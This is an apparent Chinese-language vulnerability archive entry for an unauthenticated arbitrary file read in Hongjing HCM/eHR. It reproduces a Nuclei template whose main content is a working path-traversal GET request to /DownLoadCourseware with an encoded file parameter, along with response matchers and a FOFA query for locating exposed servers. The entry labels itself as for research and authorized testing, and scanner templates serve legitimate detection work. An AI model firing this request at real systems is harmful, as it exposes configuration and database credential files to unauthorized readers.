---
title: 'hjsoft-hcm-lfi: Hongjing HCM - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: hjsoft-hcm-lfi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-lfi.yaml
biupoc_url: https://poc.biu.life/ti/7N6DbZ-ODaR4e1To3sEdZ4XFcyPmSp6Lk-qj2cwsgANkYiHoHeKSXb9OHMYnSa5GuaEfRvWYb4rrrfkpJx_lC8uHCiiEcIbs5mLP
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-lfi.yaml
- https://s4e.io/tools/hongjing-hcm-local-file-inclusion
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-downloadcourseware-lfi.yaml
- https://github.com/hanc00l/some_nuclei_templates/blob/main/HJSOFT-HCM-upload-OfficeServer.yaml
---

# hjsoft-hcm-lfi: Hongjing HCM - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7N6DbZ-ODaR4e1To3sEdZ4XFcyPmSp6Lk-qj2cwsgANkYiHoHeKSXb9OHMYnSa5GuaEfRvWYb4rrrfkpJx_lC8uHCiiEcIbs5mLP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hjsoft-hcm-lfi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file read vulnerability in the Hongjing eHR /DownLoadCourseware interface. Unauthenticated attackers can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc., causing the website to be extremely unsafe.

## PoC

```yaml
id: hjsoft-hcm-lfi

info:
  name: Hongjing HCM - Local File Inclusion
  author: s4e-io
  severity: high
  description: |
    There is an arbitrary file read vulnerability in the Hongjing eHR /DownLoadCourseware interface. Unauthenticated attackers can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc., causing the website to be extremely unsafe.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%AE%8F%E6%99%AFeHR%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3DownLoadCourseware%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
    - https://blog.csdn.net/qq_41904294/article/details/140180110
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="HJSOFT-HCM"
  tags: lfi,hjsoft,management-system,file-read,vuln

http:
  - raw:
      - |
        GET /w_selfservice/oauthservlet/%2e./.%2e/DownLoadCourseware?url=VHmj0PAATTP2HJBPAATTPcyRcHb6hPAATTP2HJFPAATTP59XObqwUZaPAATTP2HJBPAATTP6EvXjT HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and

      - type: word
        part: content_type
        words:
          - "multipart/form-data"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200903314f8fa24e0cba7186a2b0c1a54a4ac6366adf47c55128fbe86270eb984d022100c81b8c2f1317ed5bbcde10e1ef2e5da2dbd7f1c1ff2a974fa4fb35f6f11d0200:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hjsoft-hcm-lfi-hongjing-hcm-local-file-inclusion.yaml`](../../pocs/2025/2025_hjsoft-hcm-lfi-hongjing-hcm-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-lfi.yaml
- https://s4e.io/tools/hongjing-hcm-local-file-inclusion
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-downloadcourseware-lfi.yaml
- https://github.com/hanc00l/some_nuclei_templates/blob/main/HJSOFT-HCM-upload-OfficeServer.yaml
